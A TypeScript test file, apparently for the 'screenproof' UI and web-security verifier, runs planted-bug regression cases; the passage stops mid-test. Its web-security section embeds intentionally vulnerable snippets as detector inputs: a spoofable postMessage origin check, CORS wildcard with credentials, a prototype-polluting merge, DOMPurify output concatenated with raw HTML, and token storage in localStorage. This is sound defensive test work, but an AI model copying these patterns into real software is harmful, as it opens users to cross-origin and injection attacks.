// lemmascript-exempt(test-harness): Comprehensive planted-bug regression corpus across all 4 isolated fixtures and Wave 1-4 verifiers.
import { describe, expect, test } from "bun:test"
import { readFileSync } from "node:fs"
import { resolve } from "node:path"
import { buggyEffectUiSpec, cleanEffectMachineSpec, cleanEffectUiSpec } from "../fixtures/effect-ui-app/src/billing-ui"
import { createMockExactTransport } from "../fixtures/exact-app/src/transport"
import { createFakeExpoAppState, mobileScreenMachine } from "../fixtures/expo-app/src/CheckoutScreen"
import { computeCanonicalArgsDigest, verifyAgentTrace } from "../src/check/agent"
import { checkCurrencyOperation, checkCurrencyValue } from "../src/check/algebra"
import { verifyAriaLiveTrace } from "../src/check/aria-live"
import { checkCvdNonDependence } from "../src/check/color"
import { checkDarkPatterns } from "../src/check/compliance"
import { verifyCssExfilSurface } from "../src/check/css-exfil"
import { verifyFocusGraph } from "../src/check/focus"
import { verifyHeaderPolicies } from "../src/check/headers"
import { verifyI18nCatalogs } from "../src/check/i18n"
import {
  NonlinearConstraintError,
  checkClsZero,
  checkFocusNotObscured,
  checkInContextClickjacking,
  checkLayoutGeometry,
  checkVisualFocusOrder,
  interval,
  lConst,
  lMul,
  lVar,
  linearConstraint,
  validateLinearSpec,
} from "../src/check/layout"
import { verifyEditLens } from "../src/check/lenses"
import { analyzeMotionFlash } from "../src/check/motion"
import { checkWeakBisimulation } from "../src/check/plasticity"
import { checkOriginGuard } from "../src/check/postmessage"
import { verifySessionProtocol } from "../src/check/protocol"
import type { SessionRole } from "../src/check/protocol"
import { verifyRouteTable } from "../src/check/routing"
import { applyTransducer, verifySanitizer } from "../src/check/sanitizer"
import { verifySignalGraph } from "../src/check/signals"
import { verifyStatechart, verifyTemporalProperties } from "../src/check/statechart"
import type { Statechart } from "../src/check/statechart"
import { verifyMonotonicPrefixFrames, verifyPartialSchemaSafety, verifySseAbortFsm } from "../src/check/stream"
import { verifyTimedAutomaton } from "../src/check/timing"
import { checkViewSoundness } from "../src/check/view"
import { createTestHostBridge, fromEffectUiComponent, verifyEffectMachine, verifyEffectUi } from "../src/effect/index"
import { configs, rules as eslintRules } from "../src/eslint/index"
import type { AstComment, AstNode, EslintReportDescriptor, EslintRule, EslintRuleContext } from "../src/eslint/index"
import { compileExactContract, createExactAdapter, createExactDriver } from "../src/exact/index"
import { EXPO_MIN_TOUCH_TARGET, createExpoAppStateAdapter, createMobileSurfaceDriver, useExpoScreenproofMachine, verifyExpoSurfaceGeometry } from "../src/expo/index"
import { verifyEngineReceipt } from "../src/receipt"
import type { ReactHooksLike } from "../src/react/index"
import type { SurfaceGeometrySnapshot } from "../src/surface"
import { verifyAgentUiSource } from "../src/verify/agent-ui/index"
import { verifyCrossOrigin } from "../src/verify/cross-origin/index"
import { verifyHydration } from "../src/verify/hydration/index"
import { verifyStorageLensMigration } from "../src/verify/lens/index"
import { verifyOcapConfinement } from "../src/verify/ocap/index"
import { verifyProtoClobber } from "../src/verify/proto-clobber/index"
import { verifyReactComponent, verifyReactTree } from "../src/verify/react/index"
import { verifyRenderCostBudget, verifyRenderCostSource } from "../src/verify/render-cost/index"
import { verifySanitizerDominance } from "../src/verify/sanitizer/index"
import { verifySignalSource } from "../src/verify/signals/index"
import { verifyTaintHygiene } from "../src/verify/taint/index"

const ROOT = resolve(import.meta.dir, "..")
const readFixture = (...parts: readonly string[]): string => readFileSync(resolve(ROOT, "fixtures", ...parts), "utf8")
const readJsonFixture = <T>(...parts: readonly string[]): T => JSON.parse(readFixture(...parts)) as T

const createFakeHooks = (): { readonly hooks: ReactHooksLike; readonly runEffects: () => void; readonly cleanupEffects: () => void } => {
  const refs: { current: unknown }[] = []
  let refIdx = 0
  const effects: (() => void | (() => void))[] = []
  const cleanups: (() => void)[] = []

  const hooks: ReactHooksLike = {
    useRef: <T>(initial: T) => {
      if (refIdx >= refs.length) refs.push({ current: initial })
      const slot = refs[refIdx] as { current: T }
      refIdx += 1
      return slot
    },
    useEffect: (effect) => {
      effects.push(effect)
    },
    useSyncExternalStore: (subscribe, getSnapshot, getServerSnapshot) => {
      const unsub1 = subscribe(() => undefined)
      unsub1()
      const unsub2 = subscribe(() => undefined)
      cleanups.push(unsub2)
      if (getServerSnapshot !== undefined) void getServerSnapshot()
      return getSnapshot()
    },
  }

  return {
    hooks,
    runEffects: () => {
      for (const eff of effects.splice(0)) {
        const cleanup = eff()
        if (typeof cleanup === "function") cleanups.push(cleanup)
      }
    },
    cleanupEffects: () => {
      for (const cleanup of cleanups.splice(0)) cleanup()
    },
  }
}

const runEslintRule = (rule: EslintRule, nodes: readonly AstNode[], comments: readonly AstComment[] = []): EslintReportDescriptor[] => {
  const reports: EslintReportDescriptor[] = []
  const context: EslintRuleContext = {
    sourceCode: { getAllComments: () => comments },
    report: (descriptor) => {
      reports.push(descriptor)
    },
  }
  const listener = rule.create(context)
  for (const node of nodes) listener[node.type]?.(node)
  return reports
}

describe("Fixture 1: react-app (P11 & P28)", () => {
  test("P11 catches batched lost update and passes functional updater", async () => {
    const buggy = await verifyReactComponent(readFixture("react-app", "src", "components", "Counter.buggy.tsx"))
    const clean = await verifyReactComponent(readFixture("react-app", "src", "components", "Counter.clean.tsx"))
    expect(buggy.ok).toBe(false)
    expect(buggy.findings.some((f) => f.code === "batched-lost-update")).toBe(true)
    expect(clean.ok).toBe(true)
  })

  test("P11 catches async unmount race without cleanup and passes AbortController cleanup", async () => {
    const buggy = await verifyReactComponent(readFixture("react-app", "src", "components", "UserCard.buggy.tsx"))
    const clean = await verifyReactComponent(readFixture("react-app", "src", "components", "UserCard.clean.tsx"))
    expect(buggy.ok).toBe(false)
    expect(buggy.findings.some((f) => f.code === "async-unmount-race")).toBe(true)
    expect(buggy.findings.some((f) => f.code === "strictmode-resource-leak")).toBe(true)
    expect(clean.ok).toBe(true)
  })

  test("P11 catches StrictMode timer/listener leak and passes paired teardown", async () => {
    const buggy = await verifyReactComponent(readFixture("react-app", "src", "components", "Poller.buggy.tsx"))
    const clean = await verifyReactComponent(readFixture("react-app", "src", "components", "Poller.clean.tsx"))
    expect(buggy.ok).toBe(false)
    expect(buggy.findings.filter((f) => f.code === "strictmode-resource-leak").length).toBe(2)
    expect(clean.ok).toBe(true)
  })

  test("P11 catches infinite useEffect loop and proves ranked loop termination", async () => {
    const buggy = await verifyReactComponent(readFixture("react-app", "src", "components", "EffectLoop.buggy.tsx"))
    const clean = await verifyReactComponent(readFixture("react-app", "src", "components", "EffectLoop.clean.tsx"))
    expect(buggy.ok).toBe(false)
    expect(buggy.termination.status).toBe("fail")
    expect(buggy.findings.some((f) => f.code === "effect-infinite-loop")).toBe(true)
    expect(clean.ok).toBe(true)
    expect(clean.termination.status).toBe("proved")
  })

  test("P11 catches useRef render mutation and unstable sync store snapshot", async () => {
    const buggy = await verifyReactComponent(readFixture("react-app", "src", "components", "RefMutation.buggy.tsx"))
    const clean = await verifyReactComponent(readFixture("react-app", "src", "components", "RefMutation.clean.tsx"))
    expect(buggy.ok).toBe(false)
    expect(buggy.findings.some((f) => f.code === "use-ref-render-mutation")).toBe(true)
    expect(buggy.findings.some((f) => f.code === "sync-store-unstable-snapshot")).toBe(true)
    expect(clean.ok).toBe(true)
  })

  test("P11 catches missing Context Provider and passes wrapped tree", async () => {
    const label = readFixture("react-app", "src", "components", "ThemeLabel.tsx")
    const buggyRoot = readFixture("react-app", "src", "components", "ContextTree.buggy.tsx")
    const cleanRoot = readFixture("react-app", "src", "components", "ContextTree.clean.tsx")

    const buggy = await verifyReactTree({
      rootComponent: "App",
      components: [
        { name: "App", source: buggyRoot },
        { name: "ThemeLabel", source: label },
      ],
    })
    const clean = await verifyReactTree({
      rootComponent: "App",
      components: [
        { name: "App", source: cleanRoot },
        { name: "ThemeLabel", source: label },
      ],
    })
    expect(buggy.ok).toBe(false)
    expect(buggy.findings.some((f) => f.code === "missing-context-provider")).toBe(true)
    expect(clean.ok).toBe(true)
  })

  test("P28 catches SSR timezone/clock/random/env/nesting mismatches and passes pure SSR", async () => {
    const buggy = await verifyHydration(readFixture("react-app", "src", "components", "SsrBanner.buggy.tsx"))
    const clean = await verifyHydration(readFixture("react-app", "src", "components", "SsrBanner.clean.tsx"))
    expect(buggy.ok).toBe(false)
    const codes = new Set(buggy.findings.map((f) => f.code))
    expect(codes.has("hydration-clock-mismatch")).toBe(true)
    expect(codes.has("hydration-locale-timezone-mismatch")).toBe(true)
    expect(codes.has("hydration-random-mismatch")).toBe(true)
    expect(codes.has("hydration-env-branch")).toBe(true)
    expect(codes.has("hydration-external-env-call")).toBe(true)
    expect(codes.has("hydration-invalid-html-nesting")).toBe(true)
    expect(clean.ok).toBe(true)
    expect(clean.suppressedFindings.length).toBeGreaterThan(0)
  })
})

describe("Fixture 2: expo-app (geometry & AppState lifecycle)", () => {
  test("verifies iOS 44pt and Android 48dp touch targets, SafeArea, and keyboard occlusion", async () => {
    expect(EXPO_MIN_TOUCH_TARGET.ios).toBe(44)
    expect(EXPO_MIN_TOUCH_TARGET.android).toBe(48)

    const iosClean = verifyExpoSurfaceGeometry(readJsonFixture<SurfaceGeometrySnapshot>("expo-app", "snapshots", "ios-clean.json"))
    expect(iosClean.ok).toBe(true)
    expect(verifyEngineReceipt(iosClean.receipt, "screenproof/expo-surface-geometry", ["interval"]).ok).toBe(true)

    const iosBad = verifyExpoSurfaceGeometry(readJsonFixture<SurfaceGeometrySnapshot>("expo-app", "snapshots", "ios-violations.json"))
    expect(iosBad.ok).toBe(false)
    const iosRules = new Set(iosBad.diagnostics.map((d) => d.ruleId))
    expect(iosRules.has("screenproof/expo-touch-target")).toBe(true)
    expect(iosRules.has("screenproof/expo-safe-area-top")).toBe(true)
    expect(iosRules.has("screenproof/expo-keyboard-occlusion")).toBe(true)

    const androidClean = verifyExpoSurfaceGeometry(readJsonFixture<SurfaceGeometrySnapshot>("expo-app", "snapshots", "android-clean.json"))
    expect(androidClean.ok).toBe(true)

    const androidBadSnap = readJsonFixture<SurfaceGeometrySnapshot>("expo-app", "snapshots", "android-violations.json")
    const driver = createMobileSurfaceDriver({
      backend: "maestro",
      describeHierarchy: async () => androidBadSnap,
      tap: async () => undefined,
    })
    const androidBad = await driver.verifyGeometry()
    expect(androidBad.ok).toBe(false)
    const androidRules = new Set(androidBad.diagnostics.map((d) => d.ruleId))
    expect(androidRules.has("screenproof/expo-touch-target")).toBe(true)
    expect(androidRules.has("screenproof/expo-safe-area-top")).toBe(true)
    expect(androidRules.has("screenproof/expo-safe-area-bottom")).toBe(true)
    expect(androidRules.has("screenproof/expo-keyboard-occlusion")).toBe(true)
  })

  test("handles AppState backgrounding and cleans up subscriptions on unmount", () => {
    const fakeApp = createFakeExpoAppState("active")
    const adapter = createExpoAppStateAdapter(fakeApp.appState, { now: () => 500 })
    fakeApp.transition("background")
    expect(adapter.isBackground()).toBe(true)
    expect(adapter.getHistory()).toEqual([{ from: "active", to: "background", timestampMs: 500 }])
    adapter.dispose()
    expect(fakeApp.getRemovedCount()).toBe(1)

    const fakeApp2 = createFakeExpoAppState("active")
    const fakeHooks = createFakeHooks()
    const hooked = useExpoScreenproofMachine(mobileScreenMachine, {
      hooks: fakeHooks.hooks,
      appState: fakeApp2.appState,
      onBackgroundMessage: { type: "app_background" },
      onInactiveMessage: { type: "app_inactive" },
      onForegroundMessage: { type: "app_foreground" },
    })
    fakeHooks.runEffects()
    fakeApp2.transition("background")
    expect(hooked.machine.getState().status).toBe("paused")
    expect(hooked.machine.getState().backgroundTransitions).toBe(1)
    fakeApp2.transition("active")
    expect(hooked.machine.getState().status).toBe("foreground")
    fakeHooks.cleanupEffects()
    expect(fakeApp2.getRemovedCount()).toBe(1)
  })
})

describe("Fixture 3: effect-ui-app (effect >= 4.2.0 / effect/ui)", () => {
  test("passes clean Effect 4.2 queries, streams, commands, subscriptions, Clock retries, and Schema round-trips", async () => {
    const clean = verifyEffectUi(cleanEffectUiSpec)
    expect(clean.ok).toBe(true)
    expect(clean.retrySchedules).toEqual([{ id: "Clock/ExponentialRetry", delaysMs: [100, 200, 400, 500], totalDelayMs: 1200 }])
    expect(verifyEngineReceipt(clean.receipt, "screenproof/effect-ui", ["model-checker"]).ok).toBe(true)

    const machine = verifyEffectMachine(cleanEffectMachineSpec)
    expect(machine.ok).toBe(true)

    const bridge = createTestHostBridge({
      initialState: { phase: "idle" },
      getControls: (s) => [{ id: "submit", label: s.phase, x: 0, y: 0, width: 120, height: 44, occluded: false, disabled: false }],
      onAction: (s, action) => (action === "submit" ? { phase: "submitted" } : s),
    })
    const adapter = fromEffectUiComponent({
      id: cleanEffectMachineSpec.id,
      initial: cleanEffectMachineSpec.initial,
      states: cleanEffectMachineSpec.stateVariants,
      transitions: cleanEffectMachineSpec.transitions,
      createDriver: async () => bridge,
    })
    expect(adapter.framework).toBe("effect-ui")
    expect(verifyStatechart(await adapter.extractStatechart()).ok).toBe(true)
    await bridge.invokeAction("submit")
    expect(bridge.getState().phase).toBe("submitted")
  })

  test("catches planted bugs across all Effect 4.2 service categories", () => {
    const buggy = verifyEffectUi(buggyEffectUiSpec)
    expect(buggy.ok).toBe(false)
    const rules = new Set(buggy.diagnostics.map((d) => d.ruleId))
    expect(rules.has("screenproof/effect-query-cache-key-collision")).toBe(true)
    expect(rules.has("screenproof/effect-infinite-page-reset-race")).toBe(true)
    expect(rules.has("screenproof/effect-infinite-duplicate-page")).toBe(true)
    expect(rules.has("screenproof/effect-stream-no-disconnect-pause")).toBe(true)
    expect(rules.has("screenproof/effect-stream-no-reconnect")).toBe(true)
    expect(rules.has("screenproof/effect-stream-revocation-not-terminal")).toBe(true)
    expect(rules.has("screenproof/effect-command-queue-race")).toBe(true)
    expect(rules.has("screenproof/effect-command-drop-race")).toBe(true)
    expect(rules.has("screenproof/effect-command-exhaust-race")).toBe(true)
    expect(rules.has("screenproof/effect-command-switch-race")).toBe(true)
    expect(rules.has("screenproof/effect-command-unhandled-error")).toBe(true)
    expect(rules.has("screenproof/effect-subscription-leak")).toBe(true)
    expect(rules.has("screenproof/effect-subscription-non-idempotent")).toBe(true)
    expect(rules.has("screenproof/effect-subscription-dangling")).toBe(true)
    expect(rules.has("screenproof/effect-subscription-live-leak")).toBe(true)
    expect(rules.has("screenproof/effect-retry-nondeterministic-clock")).toBe(true)
    expect(rules.has("screenproof/effect-layer-merge-interleaving")).toBe(true)
    expect(rules.has("screenproof/effect-schema-roundtrip")).toBe(true)
    expect(rules.has("screenproof/effect-tagged-error-non-exhaustive")).toBe(true)
  })
})

describe("Fixture 4: exact-app (0.x contracts & transport)", () => {
  test("compiles valid 0.x contract, emits unmodeled diagnostics on unknown directives, and rejects 2.0", async () => {
    const valid = compileExactContract(readFixture("exact-app", "contracts", "checkout.contract"))
    expect(valid.ok).toBe(true)
    expect(valid.unmodeled).toHaveLength(0)
    expect(verifyStatechart(valid.statechart).ok).toBe(true)
    expect(valid.linearSpec.logic).toBe("QF_LRA")
    expect(valid.views["idle"]?.children?.[0]?.actionId).toBe("pay")

    const unmodeled = compileExactContract(readFixture("exact-app", "contracts", "checkout-unmodeled.contract"))
    expect(unmodeled.ok).toBe(true)
    expect(unmodeled.unmodeled.map((d) => d.directive)).toEqual(["layout grid", "animate", "telemetry"])
    expect(unmodeled.unmodeled.every((d) => d.code === "unmodeled")).toBe(true)

    const unsupported = compileExactContract(readFixture("exact-app", "contracts", "future-unsupported.contract"))
    expect(unsupported.ok).toBe(false)
    expect(unsupported.diagnostics.some((d) => d.code === "unsupported-version")).toBe(true)

    const transport = createMockExactTransport()
    const driver = createExactDriver(transport)
    expect(await driver.listControls()).toEqual(["email-input", "pay-btn"])
    await driver.type("email-input", "qa@example.com")
    await driver.tap("pay-btn")
    await driver.clockAdvance(200)
    await driver.clockSettle()
    expect(await driver.state()).toEqual({ phase: "done", email: "qa@example.com", clockMs: 200 })

    const adapter = createExactAdapter(readFixture("exact-app", "contracts", "checkout.contract"), transport)
    expect(adapter.framework).toBe("exact")
    expect(verifyStatechart(await adapter.extractStatechart()).ok).toBe(true)
  })
})

describe("ESLint 9 / Oxlint plugin regression corpus", () => {
  test("detects unsafe iframe sandbox, dynamic eval escapes, and unannotated exhaustive-deps", () => {
    expect(configs.recommended.rules?.["screenproof/no-unsafe-iframe-sandbox"]).toBe("error")

    const sandboxRule = eslintRules["no-unsafe-iframe-sandbox"]
    const evalRule = eslintRules["no-dynamic-eval-escape"]
    const depsRule = eslintRules["require-deps-intent"]
    expect(sandboxRule && evalRule && depsRule).toBeDefined()
    if (!sandboxRule || !evalRule || !depsRule) return

    const badIframe: AstNode = {
      type: "JSXOpeningElement",
      name: { type: "JSXIdentifier", name: "iframe" },
      attributes: [{ type: "JSXAttribute", name: { type: "JSXIdentifier", name: "sandbox" }, value: { type: "Literal", value: "allow-scripts allow-same-origin" } }],
    }
    expect(runEslintRule(sandboxRule, [badIframe])).toHaveLength(1)

    const newFn: AstNode = { type: "NewExpression", callee: { type: "Identifier", name: "Function" }, loc: { start: { line: 1, column: 0 }, end: { line: 1, column: 16 } } }
    expect(runEslintRule(evalRule, [newFn])).toHaveLength(1)

    const badDisable: AstComment[] = [
      { type: "Line", value: " eslint-disable-next-line react-hooks/exhaustive-deps", loc: { start: { line: 3, column: 0 }, end: { line: 3, column: 50 } } },
    ]
    expect(runEslintRule(depsRule, [{ type: "Program" }], badDisable)).toHaveLength(1)
  })
})

describe("Planted-bug regression corpus (P1-P32)", () => {
  test("P1: AF fails on reachable ¬q sink state", () => {
    const chart: Statechart = {
      id: "p1-sink",
      initial: "start",
      nodes: [
        { id: "start", kind: "atomic", tags: ["p"] },
        { id: "done", kind: "atomic", tags: ["q"], isTerminal: true },
        { id: "stuck", kind: "atomic", tags: ["p"], isTerminal: true },
      ],
      transitions: [
        { id: "t1", from: "start", to: "done", event: "OK", kind: "normal" },
        { id: "t2", from: "start", to: "stuck", event: "FAIL", kind: "normal" },
      ],
    }
    const report = verifyTemporalProperties(chart, [{ kind: "af", id: "reach-q", tag: "q" }])
    expect(report.ok).toBe(false)
    expect(report.findings[0]?.reason).toBe("sink")
  })

  test("P2: sibling overlap and nonlinear QF_LRA constraint rejection", () => {
    const overlap = checkLayoutGeometry({
      name: "p2-overlap",
      boxes: [
        { id: "left", x: lConst(0), y: lConst(0), width: lConst(220), height: lConst(48) },
        { id: "right", x: lConst(180), y: lConst(0), width: lConst(220), height: lConst(48) },
      ],
      viewport: { minWidth: 320, maxWidth: 640 },
    })
    expect(overlap.ok).toBe(false)
    expect(overlap.diagnostics.some((d) => d.ruleId === "screenproof/layout-overlap")).toBe(true)

    expect(() => lMul(lVar("W"), lVar("S"))).toThrow(NonlinearConstraintError)
    const nlDiags = validateLinearSpec({
      name: "p2-nl",
      logic: "QF_LRA",
      variables: [{ name: "W" }, { name: "S" }],
      constraints: [linearConstraint("nl", { kind: "mul", left: lVar("W"), right: lVar("S") }, "<=", lConst(1000))],
    })
    expect(nlDiags[0]?.ruleId).toBe("screenproof/layout-nonlinear-constraint")
  })

  test("P3: nested <button> across composed ViewIR", () => {
    const res = checkViewSoundness({
      screen: "p3-projects",
      states: [
        {
          name: "loaded",
          kind: "data",
          root: {
            componentName: "Card",
            tag: "button",
            children: [{ componentName: "DeleteButton", tag: "button", text: "Delete" }],
          },
        },
      ],
    })
    expect(res.ok).toBe(false)
    expect(res.diagnostics.some((d) => d.ruleId === "screenproof/view-nested-interactive")).toBe(true)
  })

  test("P4 & P16a: modal focus trap and Focus-Cliff on unmount", () => {
    const res = verifyFocusGraph({
      initialFocusId: "open-btn",
      nodes: [
        { id: "open-btn", kind: "control" },
        { id: "dialog", kind: "dialog" },
        { id: "ok-btn", kind: "control", parent: "dialog" },
        { id: "cancel-btn", kind: "control", parent: "dialog" },
        { id: "row-1", kind: "control" },
        { id: "row-1-del", kind: "control", parent: "row-1" },
        { id: "body", kind: "body" },
      ],
      edges: [
        { from: "open-btn", to: "ok-btn", kind: "open" },
        { from: "ok-btn", to: "cancel-btn", kind: "tab" },
        { from: "cancel-btn", to: "ok-btn", kind: "tab" },
        { from: "open-btn", to: "row-1-del", kind: "tab" },
      ],
      unmounts: [{ id: "delete-row-1", unmountedNodeId: "row-1", currentlyFocusedId: "row-1-del", fallbackFocusId: "body" }],
    })
    expect(res.ok).toBe(false)
    expect(res.trapSccs.length).toBe(1)
    expect(res.focusCliffs).toEqual(["delete-row-1"])
  })

  test("P5: safe-integer currency guard rejects fractional float and overflow", () => {
    expect(checkCurrencyValue(1999).ok).toBe(true)
    expect(checkCurrencyValue(19.99).ok).toBe(false)
    expect(checkCurrencyOperation(Number.MAX_SAFE_INTEGER, "add", 1).ok).toBe(false)
  })

  test("P6: session-type deadlock", () => {
    const client: SessionRole = {
      name: "client",
      initial: "wait",
      states: ["wait", "done"],
      terminalStates: ["done"],
      steps: [{ from: "wait", to: "done", direction: "recv", message: "PING" }],
    }
    const server: SessionRole = {
      name: "server",
      initial: "wait",
      states: ["wait", "done"],
      terminalStates: ["done"],
      steps: [{ from: "wait", to: "done", direction: "recv", message: "PONG" }],
    }
    expect(verifySessionProtocol(client, server).findings.some((f) => f.code === "deadlock")).toBe(true)
  })

  test("P7: shadowed route detection", () => {
    const rep = verifyRouteTable({
      routes: [
        { id: "catchAll", pattern: "/*" },
        { id: "user", pattern: "/users/:id" },
      ],
    })
    expect(rep.ok).toBe(false)
    expect(rep.findings.some((f) => f.code === "route-shadowed" && f.routeId === "user")).toBe(true)
  })

  test("P8a: missing CLDR plural category", () => {
    const rep = verifyI18nCatalogs({
      sourceLocale: "en",
      catalogs: {
        en: { items: { one: "{count} item", other: "{count} items" } },
        ar: { items: { one: "{count}", other: "{count}" } },
      },
    })
    expect(rep.ok).toBe(false)
    expect(rep.findings.some((f) => f.code === "missing-plural-category" && f.locale === "ar")).toBe(true)
  })

  test("P9: DBM maxZones cap returns inconclusive", () => {
    const rep = verifyTimedAutomaton(
      {
        id: "p9-debounce",
        clocks: ["t"],
        initial: "idle",
        locations: [{ id: "idle" }, { id: "waiting", invariants: [{ clock: "t", op: "<=", value: 50 }] }, { id: "fired", tags: ["fired"], isTerminal: true }],
        transitions: [
          { id: "e1", from: "idle", to: "waiting", event: "TYPE", resets: ["t"] },
          { id: "e2", from: "waiting", to: "fired", event: "TIMEOUT", guards: [{ clock: "t", op: ">=", value: 50 }] },
        ],
      },
      [{ kind: "af", id: "reach", targetTag: "fired" }],
      { maxZones: 1 }
    )
    expect(rep.ok).toBe(false)
    expect(rep.inconclusive).toBe(true)
    expect(rep.findings.some((f) => f.code === "zone-cap-exceeded")).toBe(true)
  })

  test("P10: plasticity weak bisimulation flags missing action on compact surface", () => {
    const web = { id: "web", initial: "w0", states: ["w0", "w1"], transitions: [{ from: "w0", to: "w1", label: "submit" }] }
    const mobile = { id: "mobile", initial: "m0", states: ["m0", "m1"], transitions: [{ from: "m0", to: "m1", label: "cancel" }] }
    const rep = checkWeakBisimulation(web, mobile)
    expect(rep.equivalent).toBe(false)
    expect(rep.missingInB).toContain("submit")
  })

  test("P13a & P13b: sticky-header occlusion and in-context clickjacking", () => {
    const occ = checkFocusNotObscured({
      viewportHeight: 600,
      scrollPaddingTop: 8,
      scrollPaddingBottom: 0,
      fixedTopHeight: 72,
      fixedBottomHeight: 0,
      targets: [{ id: "email", x: 20, y: 40, width: 200, height: 44 }],
      floatingOverlays: [{ id: "fab", x: 180, y: 50, width: 60, height: 60, zIndex: 50 }],
    })
    expect(occ.ok).toBe(false)
    expect(occ.diagnostics.some((d) => d.ruleId === "screenproof/focus-obscured-top")).toBe(true)

    const jack = checkInContextClickjacking({
      frameAncestorsCsp: "*",
      actions: [{ id: "delete", x: 100, y: 100, width: 120, height: 40, zIndex: 1, ancestorOpacities: [0.5, interval(0.4, 0.9)], minVisibleOpacity: 0.9 }],
      overlays: [{ id: "trap", x: 100, y: 100, width: 120, height: 40, zIndex: 10, opacity: 0.01 }],
    })
    expect(jack.ok).toBe(false)
    expect(jack.diagnostics.some((d) => d.ruleId === "screenproof/clickjacking-overlay")).toBe(true)
    expect(jack.diagnostics.some((d) => d.ruleId === "screenproof/clickjacking-frame-ancestors")).toBe(true)
  })

  test("P14 & P15: CVD collision and CSS order mismatch", () => {
    const cvd = checkCvdNonDependence([{ id: "badge", colorA: "#cc3311", colorB: "#449922" }])
    expect(cvd.ok).toBe(false)
    expect(cvd.diagnostics.some((d) => d.ruleId === "screenproof/cvd-non-dependence")).toBe(true)

    const order = checkVisualFocusOrder(
      [
        { id: "a", domIndex: 0, visualRow: 0, visualCol: 1, cssOrder: 2 },
        { id: "b", domIndex: 1, visualRow: 0, visualCol: 0, cssOrder: 1 },
      ],
      { containerFlexDirection: "row-reverse" }
    )
    expect(order.ok).toBe(false)
    expect(order.diagnostics.some((d) => d.ruleId === "screenproof/visual-order-css-order")).toBe(true)
  })

  test("P16b, P17 & P18a: aria-live storm, CLS shift, and 3Hz multi-flash", () => {
    const live = verifyAriaLiveTrace(
      [
        { kind: "mount", regionId: "alerts", politeness: "assertive", timeMs: 0 },
        { kind: "announce", regionId: "alerts", message: "A", timeMs: 0 },
        { kind: "announce", regionId: "alerts", message: "B", timeMs: 100 },
        { kind: "announce", regionId: "alerts", message: "C", timeMs: 200 },
        { kind: "announce", regionId: "alerts", message: "D", timeMs: 300 },
      ],
      { maxAnnouncementsPerWindow: 3, maxAssertivePerWindow: 2, windowMs: 1000, minPreMountLeadMs: 16 }
    )
    expect(live.ok).toBe(false)
    expect(live.findings.some((f) => f.code === "rate-limit-storm")).toBe(true)

    const cls = checkClsZero([{ id: "hero", before: { x: 0, y: 0, width: 800, height: 400 }, after: { x: 0, y: 32, width: 800, height: 560 }, isMedia: true }])
    expect(cls.ok).toBe(false)
    expect(cls.diagnostics.some((d) => d.ruleId === "screenproof/cls-shift")).toBe(true)

    const flash = analyzeMotionFlash({
      name: "strobe",
      durationMs: 1000,
      iterationCount: 1,
      keyframes: [
        { offset: 0, luminance: 0.0 },
        { offset: 12, luminance: 0.9 },
        { offset: 25, luminance: 0.0 },
        { offset: 37, luminance: 0.9 },
        { offset: 50, luminance: 0.0 },
        { offset: 62, luminance: 0.9 },
        { offset: 75, luminance: 0.0 },
        { offset: 87, luminance: 0.9 },
        { offset: 100, luminance: 0.0 },
      ],
    })
    expect(flash.ok).toBe(false)
    expect(flash.maxGeneralFlashesPerSec).toBeGreaterThan(3)
  })

  test("P19 & P20: PII leak and dark pattern + drip pricing", async () => {
    const pii = await verifyTaintHygiene([
      {
        path: "leak.ts",
        code: `
          export const leak = (userEmail: string, authToken: string) => {
            console.log(userEmail)
            localStorage.setItem("tok", authToken)
          }
        `,
      },
    ])
    expect(pii.ok).toBe(false)
    expect(pii.findings.some((f) => f.sink === "console")).toBe(true)
    expect(pii.findings.some((f) => f.sink === "storage")).toBe(true)

    const dark = checkDarkPatterns({
      consentFsm: {
        name: "banner",
        initial: "open",
        positiveGoal: "accepted",
        negativeGoal: "rejected",
        positiveLabel: "Accept",
        negativeLabel: "Reject",
        transitions: [
          { from: "open", to: "accepted", action: "accept" },
          { from: "open", to: "prefs", action: "prefs" },
          { from: "prefs", to: "rejected", action: "reject" },
        ],
      },
      toggles: [{ id: "ads", category: "marketing", initialChecked: true }],
      pricing: {
        name: "checkout",
        displayedTotalCents: 4900,
        chargeTotalCents: 6400,
        lineItems: [
          { label: "Ticket", amountCents: 4900, disclosedUpfront: true },
          { label: "Fee", amountCents: 1500, disclosedUpfront: false },
        ],
      },
    })
    expect(dark.ok).toBe(false)
    expect(dark.diagnostics.some((d) => d.ruleId === "screenproof/compliance-fsm-asymmetry")).toBe(true)
    expect(dark.diagnostics.some((d) => d.ruleId === "screenproof/compliance-drip-pricing")).toBe(true)
  })

  test("P21, P22, P23, P24, P25 & P26: web security corpus", async () => {
    const origin = checkOriginGuard({ kind: "includes", substring: "app.example" }, ["https://app.example"])
    expect(origin.ok).toBe(false)
    expect(origin.witness).toBe("https://app.example.attacker.test")

    const bridge = await verifyCrossOrigin(
      [
        {
          path: "bridge.ts",
          code: `window.addEventListener("message", (event) => { if (event.origin.includes("app.example")) window.parent.postMessage("ok", "*") })`,
        },
      ],
      { allowedOrigins: ["https://app.example"] }
    )
    expect(bridge.ok).toBe(false)
    expect(bridge.findings.some((f) => f.code === "origin-guard-spoofable")).toBe(true)

    const headers = verifyHeaderPolicies([
      {
        route: "/api/me",
        sensitive: true,
        contentType: "json",
        headers: { "Access-Control-Allow-Origin": "*", "Access-Control-Allow-Credentials": "true", "Set-Cookie": "sid=1; SameSite=None" },
        setsCookie: true,
      },
    ])
    expect(headers.ok).toBe(false)
    expect(headers.findings.some((f) => f.code === "cors-wildcard-credentials")).toBe(true)

    const proto = await verifyProtoClobber([
      { path: "merge.ts", code: `export const merge = (t: Record<string, unknown>, s: Record<string, unknown>) => { for (const k of Object.keys(s)) { t[k] = s[k] } }` },
    ])
    expect(proto.ok).toBe(false)
    expect(proto.findings.some((f) => f.code === "unguarded-proto-write")).toBe(true)

    const escaper = {
      name: "escapeHtml",
      kind: "escaper" as const,
      rules: [
        { from: "&", to: "&amp;" },
        { from: "<", to: "&lt;" },
        { from: ">", to: "&gt;" },
        { from: '"', to: "&quot;" },
        { from: "'", to: "&#39;" },
      ],
      forbiddenOutputChars: ["<", ">", '"', "'"],
    }
    expect(applyTransducer(escaper, "&amp;")).toBe("&amp;amp;")
    expect(verifySanitizer(escaper).ok).toBe(true)

    const concat = await verifySanitizerDominance(
      [
        {
          path: "view.tsx",
          code: `export const View = ({ x, extra }: { x: string; extra: string }) => <div dangerouslySetInnerHTML={{ __html: DOMPurify.sanitize(x) + extra }} />`,
        },
      ],
      { cspHeaders: ["trusted-types safe-only"] }
    )
    expect(concat.ok).toBe(false)
